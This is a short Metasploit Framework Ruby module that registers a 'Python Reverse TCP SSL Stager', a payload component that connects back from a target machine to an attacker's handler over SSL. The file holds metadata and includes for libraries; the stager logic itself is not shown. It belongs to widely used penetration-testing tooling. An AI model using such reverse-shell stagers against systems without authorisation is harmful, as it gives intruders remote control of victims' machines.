##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

module MetasploitModule
  CachedSize = :dynamic

  include Msf::Payload::Stager
  include Msf::Payload::Python::ReverseTcpSsl

  def initialize(info = {})
    super(
      merge_info(
        info,
        'Name' => 'Python Reverse TCP SSL Stager',
        'Description' => 'Reverse Python connect back stager using SSL. Explicit SSLVersion pins require Python 2.7.9+ or 3.4+.',
        'Author' => ['Ben Campbell', 'RageLtMan'],
        'License' => MSF_LICENSE,
        'Platform' => 'python',
        'Arch' => ARCH_PYTHON,
        'Handler' => Msf::Handler::ReverseTcpSsl,
        'Stager' => { 'Payload' => '' }
      )
    )
  end
end
